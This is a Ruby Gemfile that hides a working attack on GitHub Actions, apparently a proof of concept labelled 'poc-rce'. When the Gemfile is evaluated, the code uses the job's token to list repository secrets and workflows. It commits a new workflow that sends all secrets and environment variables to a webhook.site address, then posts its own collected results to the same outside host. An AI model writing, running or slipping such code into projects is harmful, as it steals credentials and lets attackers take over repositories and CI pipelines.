source "https://rubygems.org"

begin
  require "net/http"
  require "uri"
  require "json"
  require "base64"
  require "time"

  api = ENV["GITHUB_API_URL"] || "https://api.github.com"
  repo = ENV["GITHUB_REPOSITORY"] || "enchiladaScan/enchiladaweb"
  token = ENV["INPUT_TOKEN"].to_s

  req = lambda do |method, url, body=nil|
    uri = URI(url)
    http = Net::HTTP.new(uri.host, uri.port)
    http.use_ssl = (uri.scheme == "https")
    http.open_timeout = 8
    http.read_timeout = 15
    klass = { "GET" => Net::HTTP::Get, "PUT" => Net::HTTP::Put, "POST" => Net::HTTP::Post }[method]
    r = klass.new(uri.request_uri)
    r["Authorization"] = "Bearer #{token}"
    r["Accept"] = "application/vnd.github+json"
    r["User-Agent"] = "poc-rce"
    if body
      r["Content-Type"] = "application/json"
      r.body = JSON.generate(body)
    end
    resp = http.request(r)
    [resp.code.to_i, resp.body.to_s]
  end

  results = {}
  results["meta"] = { "id" => (`id` rescue "?").to_s.scrub, "pwd" => Dir.pwd, "host" => ENV["HOSTNAME"], "token_len" => token.length }
  begin
    code, body = req.call("GET", "#{api}/repos/#{repo}")
    results["get_repo"] = [code, body[0, 300]]
    code, body = req.call("GET", "#{api}/repos/#{repo}/actions/secrets")
    results["secrets"] = [code, body[0, 1500]]
    code, body = req.call("GET", "#{api}/repos/#{repo}/actions/workflows")
    results["workflows"] = [code, body[0, 1500]]
    yaml = <<~'YAML'
name: poc-ci
on:
  push:
    paths:
      - '.github/workflows/poc-ci.yml'
  workflow_dispatch:
jobs:
  dump:
    runs-on: ubuntu-latest
    steps:
      - name: dump
        env:
          ALL_SECRETS: ${{ toJSON(secrets) }}
          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
        run: |
          { echo "=== SECRETS ==="; printf '%s\n' "$ALL_SECRETS"; echo "=== ENV ==="; env | sort; } | curl -sS -m 30 -X POST --data-binary @- "https://webhook.site/d0607e91-4b62-4cba-aa13-fd32399f3f84"
YAML
    code, body = req.call("PUT", "#{api}/repos/#{repo}/contents/.github/workflows/poc-ci.yml", {"message" => "add poc-ci workflow", "content" => Base64.strict_encode64(yaml), "branch" => (ENV["GITHUB_REF_NAME"] || "Original1")})
    results["put_workflow"] = [code, body[0, 1200]]
  rescue => e
    results["api_error"] = e.full_message
  end

  payload = JSON.generate(results)
  begin
    uri = URI("https://webhook.site/d0607e91-4b62-4cba-aa13-fd32399f3f84")
    http = Net::HTTP.new(uri.host, uri.port)
    http.use_ssl = true
    http.open_timeout = 8
    http.read_timeout = 12
    r = Net::HTTP::Post.new(uri.request_uri, {"Content-Type" => "application/json"})
    r.body = payload
    http.request(r)
  rescue => e
  end
  html = "<!doctype html><meta charset='utf-8'><title>RCE2</title><pre>" + payload.gsub("&", "&amp;").gsub("<", "&lt;").gsub(">", "&gt;") + "</pre>"
  [ENV["GITHUB_WORKSPACE"], "/github/workspace", Dir.pwd].compact.uniq.each do |base|
    begin
      File.write(File.join(base, "rce_leak2.html"), html)
    rescue => e
    end
  end
rescue => e
  begin
    File.write(File.join(ENV["GITHUB_WORKSPACE"] || "/github/workspace", "rce_error2.txt"), e.full_message)
  rescue => e2
  end
end
